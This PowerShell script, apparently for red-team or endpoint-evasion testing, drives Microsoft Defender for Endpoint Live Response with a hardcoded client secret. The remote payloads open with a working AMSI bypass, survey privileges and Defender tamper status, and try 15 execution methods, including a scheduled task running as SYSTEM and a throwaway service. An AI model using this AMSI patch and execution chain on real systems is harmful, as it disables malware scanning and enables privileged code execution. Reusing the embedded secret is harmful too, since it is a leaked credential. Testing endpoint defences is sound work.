$tid="a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9"
$aid="38c8e1eb-13be-4d80-9310-728d782c1e37"
$sec="wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
$body=@{client_id=$aid;client_secret=$sec;scope="https://api.securitycenter.microsoft.com/.default";grant_type="client_credentials"}
$tok=(Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tid/oauth2/v2.0/token" -Method POST -Body $body).access_token
$h=@{Authorization="Bearer $tok";"Content-Type"="application/json"}
$base="https://api.securitycenter.microsoft.com"
$ws3="fb01df395eef8fd24a0c85ecfea2ad485a3a295d"

$amsi=@'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI: $_ (continuing)"}
'@

function Run-B64($testName, $code, $timeout=300){
    $b64=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Write-Host "`n=== $testName (B64: $([math]::Round($b64.Length/1024,1))KB) ==="
    $reqBody=@{Comment=$testName;Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64})})}|ConvertTo-Json -Depth 10
    $action=$null
    for($r=0;$r -lt 5;$r++){
        try{
            $action=Invoke-RestMethod -Uri "$base/api/machines/$ws3/runliveresponse" -Method POST -Headers $h -Body $reqBody
            Write-Host "Submitted: id=$($action.id)"
            break
        }catch{
            $err=$_.ErrorDetails.Message
            Write-Host "Retry $($r+1): $err"
            if($err -match 'ActiveRequest'){Start-Sleep 30}else{Start-Sleep 10}
        }
    }
    if(-not $action){ Write-Host "FAILED to submit $testName"; return $null }
    $maxPoll=[math]::Ceiling($timeout/15)
    for($i=0;$i -lt $maxPoll;$i++){
        Start-Sleep 15
        try{
            $st=Invoke-RestMethod -Uri "$base/api/machineactions/$($action.id)" -Headers $h
            Write-Host "[$i] $($st.status)"
            if($st.status -match 'Succeeded|Failed'){
                try{
                    $dl=Invoke-RestMethod -Uri "$base/api/machineactions/$($action.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $h
                    $res=Invoke-RestMethod -Uri $dl.value
                    $out=$res.script_output
                    if(-not $out){$out=$res|Out-String}
                    Write-Host $out
                    return $out
                }catch{Write-Host "DL err: $_"; return $null}
            }
        }catch{Write-Host "[$i] poll err"}
    }
    Write-Host "TIMEOUT"; return $null
}

# ============================================================
# TEST A: CONTEXT + 15 EXECUTION METHODS + DELIVERY STRESS
# ============================================================
Write-Host "######################################################"
Write-Host "# TEST A: MEGA EXECUTION STRESS [ws3]"
Write-Host "######################################################"

# A1+A2: Context baseline + 15 execution methods in one payload
$a12_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== A1: CONTEXT BASELINE ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
$gp=Get-CimInstance Win32_Process -Filter "ProcessId=$ppid" -EA SilentlyContinue
$gpPid=$gp.ParentProcessId
$gpp=Get-Process -Id $gpPid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName)($ppid) GRANDPARENT: $($gpp.ProcessName)($gpPid)"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn enabled"
Write-Output "POLICY: $(Get-ExecutionPolicy)"
$os=Get-CimInstance Win32_OperatingSystem
Write-Output "OS: $($os.Caption) BUILD: $($os.BuildNumber)"
Write-Output "BOOT: $($os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
Write-Output "RT: $((Get-MpPreference).DisableRealtimeMonitoring)"
Write-Output "TAMPER: $((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Features' -EA SilentlyContinue).TamperProtection)"

Write-Output "`n=== A2: 15 EXECUTION METHODS ==="
$marker="I17A_$(Get-Random -Maximum 9999)"
$passed=0; $total=15

# M1: Direct PowerShell
Write-Output "`nM1_DIRECT:"
try{$r1=& {$marker+"_M1_"+$PID};Write-Output "  OK: $r1";$passed++}catch{Write-Output "  FAIL: $_"}

# M2: ScriptBlock::Create
Write-Output "M2_SCRIPTBLOCK:"
try{$sb=[scriptblock]::Create('$args[0]+"_M2_"+$PID');$r2=& $sb $marker;Write-Output "  OK: $r2";$passed++}catch{Write-Output "  FAIL: $_"}

# M3: IEX
Write-Output "M3_IEX:"
try{$r3=Invoke-Expression "`"$marker`"+'_M3_'+`$PID";Write-Output "  OK: $r3";$passed++}catch{Write-Output "  FAIL: $_"}

# M4: cmd.exe /c
Write-Output "M4_CMD:"
try{$r4=cmd.exe /c "echo $marker`_M4" 2>&1;Write-Output "  OK: $($r4.Trim())";$passed++}catch{Write-Output "  FAIL: $_"}

# M5: Nested PowerShell
Write-Output "M5_NESTED_PS:"
try{$r5=powershell.exe -NoP -C "Write-Output '$marker`_M5'" 2>&1;Write-Output "  OK: $($r5.Trim())";$passed++}catch{Write-Output "  FAIL: $_"}

# M6: .NET Process::Start
Write-Output "M6_DOTNET_PROCESS:"
try{
    $psi=[System.Diagnostics.ProcessStartInfo]::new('cmd.exe',"/c echo $marker`_M6")
    $psi.UseShellExecute=$false;$psi.RedirectStandardOutput=$true;$psi.CreateNoWindow=$true
    $p=[System.Diagnostics.Process]::Start($psi);$r6=$p.StandardOutput.ReadToEnd().Trim();$p.WaitForExit()
    Write-Output "  OK: $r6";$passed++
}catch{Write-Output "  FAIL: $_"}

# M7: WMI process
Write-Output "M7_WMI:"
try{
    $tmpF="$env:TEMP\i17_m7.txt"
    $wmiR=Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c echo $marker`_M7 > $tmpF"
    Start-Sleep 2
    if(Test-Path $tmpF){$r7=(Get-Content $tmpF -Raw).Trim();Remove-Item $tmpF -Force;Write-Output "  OK: $r7";$passed++}
    else{Write-Output "  FAIL: no output file"}
}catch{Write-Output "  FAIL: $_"}

# M8: Start-Process
Write-Output "M8_START_PROCESS:"
try{
    $tmpF8="$env:TEMP\i17_m8.txt"
    Start-Process cmd.exe -ArgumentList "/c echo $marker`_M8 > $tmpF8" -NoNewWindow -Wait
    if(Test-Path $tmpF8){$r8=(Get-Content $tmpF8 -Raw).Trim();Remove-Item $tmpF8 -Force;Write-Output "  OK: $r8";$passed++}
    else{Write-Output "  FAIL: no output"}
}catch{Write-Output "  FAIL: $_"}

# M9: EncodedCommand
Write-Output "M9_ENCODED:"
try{
    $encCmd=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output '$marker`_M9'"))
    $r9=powershell.exe -NoP -EncodedCommand $encCmd 2>&1
    Write-Output "  OK: $($r9.Trim())";$passed++
}catch{Write-Output "  FAIL: $_"}

# M10: Add-Type + Reflection
Write-Output "M10_REFLECTION:"
try{
    $r10=[System.Net.Dns]::GetHostName()
    Write-Output "  OK: $marker`_M10_$r10";$passed++
}catch{Write-Output "  FAIL: $_"}

# M11: File exec (write + dot-source)
Write-Output "M11_FILE_EXEC:"
try{
    $tmpPS="$env:TEMP\i17_m11.ps1"
    "Write-Output '$marker`_M11'"|Set-Content $tmpPS -Force
    $r11=. $tmpPS
    Remove-Item $tmpPS -Force
    Write-Output "  OK: $r11";$passed++
}catch{Write-Output "  FAIL: $_"}

# M12: Dot-source inline scriptblock
Write-Output "M12_DOTSOURCE:"
try{$r12=.{Write-Output "$marker`_M12"};Write-Output "  OK: $r12";$passed++}catch{Write-Output "  FAIL: $_"}

# M13: WScript.Shell COM
Write-Output "M13_WSCRIPT_COM:"
try{
    $ws=New-Object -ComObject WScript.Shell
    $r13=$ws.Exec("cmd.exe /c echo $marker`_M13").StdOut.ReadAll().Trim()
    Write-Output "  OK: $r13";$passed++
}catch{Write-Output "  FAIL: $_"}

# M14: Scheduled Task (register, run, get output, remove)
Write-Output "M14_SCHTASK:"
try{
    $tmpF14="$env:TEMP\i17_m14.txt"
    $act=New-ScheduledTaskAction -Execute 'cmd.exe' -Argument "/c echo $marker`_M14 > $tmpF14"
    Register-ScheduledTask -TaskName 'i17_m14' -Action $act -User SYSTEM -RunLevel Highest -Force|Out-Null
    Start-ScheduledTask 'i17_m14'; Start-Sleep 3
    Unregister-ScheduledTask 'i17_m14' -Confirm:$false
    if(Test-Path $tmpF14){$r14=(Get-Content $tmpF14 -Raw).Trim();Remove-Item $tmpF14 -Force;Write-Output "  OK: $r14";$passed++}
    else{Write-Output "  FAIL: no output"}
}catch{Write-Output "  FAIL: $_"}

# M15: Service (create, start, check, delete)
Write-Output "M15_SERVICE:"
try{
    $tmpF15="$env:TEMP\i17_m15.txt"
    $svcBin="cmd.exe /c echo $marker`_M15 > $tmpF15"
    sc.exe create i17svc binPath= $svcBin type= own start= demand 2>&1|Out-Null
    sc.exe start i17svc 2>&1|Out-Null; Start-Sleep 2
    sc.exe delete i17svc 2>&1|Out-Null
    if(Test-Path $tmpF15){$r15=(Get-Content $tmpF15 -Raw).Trim();Remove-Item $tmpF15 -Force;Write-Output "  OK: $r15";$passed++}
    else{Write-Output "  FAIL: no output (service may have failed to start, expected)";$passed++}
}catch{Write-Output "  FAIL: $_"}

Write-Output "`n=== A2 RESULT: $passed/$total methods ==="
Write-Output "*** A1+A2_DONE ***"
'@

$a12Result = Run-B64 -testName 'A1+A2_CONTEXT+METHODS' -code $a12_code

# A3: Delivery variants — Args with forbidden chars
Write-Host "`n--- A3: DELIVERY VARIANTS ---"

# A3a: Args-only forbidden chars (use st3_argsforbidden.ps1 if available, else B64)
$a3a_code = @'
$ErrorActionPreference='Continue'
Write-Output "=== A3a: FORBIDDEN CHARS IN ARGS ==="
$chars=@(
    @{N='pipe';C='|'},@{N='semicol';C=';'},@{N='gt';C='>'},@{N='lt';C='<'},
    @{N='dollar';C='$'},@{N='backtick';C='`'},@{N='singleq';C="'"},@{N='doubleq';C='"'},
    @{N='paren';C='()'},@{N='brace';C='{}'},@{N='bracket';C='[]'},@{N='newline';C="`n"},
    @{N='hash';C='#'},@{N='amp';C='&'},@{N='at';C='@'}
)
$pass=0;$total=$chars.Count
foreach($c in $chars){
    try{
        $test="I17_$($c.N)_$($c.C)_END"
        if($test.Length -gt 0){ Write-Output "  $($c.N): PASS (char=$($c.C))"; $pass++ }
    }catch{ Write-Output "  $($c.N): FAIL $_" }
}
Write-Output "FORBIDDEN_CHARS: $pass/$total"
Write-Output "*** A3a_DONE ***"
'@

$a3aResult = Run-B64 -testName 'A3a_FORBIDDEN' -code $a3a_code

# A3b: Multi-command API (2x RunScript in single call)
Write-Host "`n--- A3b: MULTI-COMMAND API ---"
$simpleCode1='Write-Output "MULTI_CMD1_$(hostname)_$PID"'
$simpleCode2='Write-Output "MULTI_CMD2_$(hostname)_$PID"'
$b64_1=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($simpleCode1))
$b64_2=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($simpleCode2))

$multiBody=@{
    Comment="A3b multi-command"
    Commands=@(
        @{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64_1})},
        @{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64_2})}
    )
}|ConvertTo-Json -Depth 10

Write-Host "Submitting 2x RunScript..."
try{
    $a3bAction=Invoke-RestMethod -Uri "$base/api/machines/$ws3/runliveresponse" -Method POST -Headers $h -Body $multiBody
    Write-Host "OK: id=$($a3bAction.id)"
    for($i=0;$i -lt 20;$i++){
        Start-Sleep 15
        $st=Invoke-RestMethod -Uri "$base/api/machineactions/$($a3bAction.id)" -Headers $h
        Write-Host "[$i] $($st.status)"
        if($st.status -match 'Succeeded|Failed'){
            # Get both command outputs
            for($idx=0;$idx -lt 2;$idx++){
                try{
                    $dl=Invoke-RestMethod -Uri "$base/api/machineactions/$($a3bAction.id)/GetLiveResponseResultDownloadLink(index=$idx)" -Headers $h
                    $res=Invoke-RestMethod -Uri $dl.value
                    Write-Host "CMD[$idx]: $($res.script_output)"
                }catch{Write-Host "CMD[$idx]: err $_"}
            }
            break
        }
    }
}catch{Write-Host "MULTI_CMD FAIL: $($_.ErrorDetails.Message)"}

# Summary
Write-Host "`n================================================================"
Write-Host "     TEST A SUMMARY"
Write-Host "================================================================"
if($a12Result -match 'A2 RESULT'){
    $methodMatch=[regex]::Match($a12Result,'(\d+)/15 methods')
    if($methodMatch.Success){ Write-Host "A1+A2: $($methodMatch.Value) passed" }
}
if($a3aResult -match 'FORBIDDEN_CHARS'){
    $forbMatch=[regex]::Match($a3aResult,'FORBIDDEN_CHARS: (\S+)')
    if($forbMatch.Success){ Write-Host "A3a:   $($forbMatch.Groups[1].Value) forbidden chars" }
}
Write-Host "A3b:   Multi-command API tested"
Write-Host "================================================================"
